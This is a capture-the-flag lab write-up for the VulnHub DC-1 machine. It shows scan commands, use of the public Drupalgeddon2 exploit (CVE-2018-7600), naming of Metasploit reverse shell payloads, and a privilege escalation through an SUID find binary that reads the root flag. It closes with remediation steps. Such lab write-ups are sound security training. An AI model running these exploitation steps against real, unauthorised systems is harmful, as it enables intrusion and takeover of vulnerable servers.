# DC-1 (VulnHub) 🏴

> **Target:** `192.168.56.102` (Debian, Host-Only) · **Date:** 2026-12-22 · **Path:** Drupal 7 RCE → SUID `find` → Root

---

## 🔎 Recon & Scan

```bash
sudo nmap -sn 192.168.56.0/24
nmap -sV 192.168.56.102
```

Open ports: `22` (OpenSSH), `80` (Apache), `111` (rpcbind).

`/CHANGELOG.txt` gave `404 Not Found` on this box, so I fingerprinted it from HTML metadata and `whatweb`:

```bash
curl -s http://192.168.56.102/ | grep -i generator
whatweb http://192.168.56.102/
```

Confirmed **Drupal 7**.

---

## 💥 Foothold (Manual — CVE-2018-7600)

Grabbed `44449.rb` (Drupalgeddon2) from offline Exploit-DB:

```bash
searchsploit drupal 7
searchsploit -m 44449
```

First run threw a missing gem error (`highline/import`). Installed it and ran the exploit:

```bash
sudo apt install -y ruby-highline
ruby 44449.rb http://192.168.56.102
```

Landed a `DC-1>>` prompt as `www-data` and read `/var/www/flag1.txt` (hints at `settings.php`).

*Also tested Metasploit's `drupal_drupalgeddon2` afterwards to compare — the default `php/meterpreter/reverse_tcp` kept crashing and looping on old PHP. Switching to `php/reverse_php` avoids that.*

---

## 👑 Privilege Escalation (SUID `find`)

```bash
find / -perm -4000 -type f 2>/dev/null
```

Spotted `/usr/bin/find` with the SUID bit set. Using `/bin/sh -p` threw `Illegal option -p` (old Debian uses `dash`), so running commands directly via `-exec` worked cleanly:

```bash
find /var/www -maxdepth 0 -exec id \;
find /var/www -maxdepth 0 -exec cat /root/thefinalflag.txt \;
```

---

## 📌 Key Notes
- Always fall back to `whatweb` / HTML headers when `CHANGELOG.txt` is 404.
- Public exploits often miss small dependencies like `ruby-highline` — just read the error and install.
- Older Debian `/bin/sh` (`dash`) rejects `-p`; run binaries straight inside `find -exec`.
- Fix: patch Drupal core & remove SUID from `find` (`chmod u-s /usr/bin/find`).
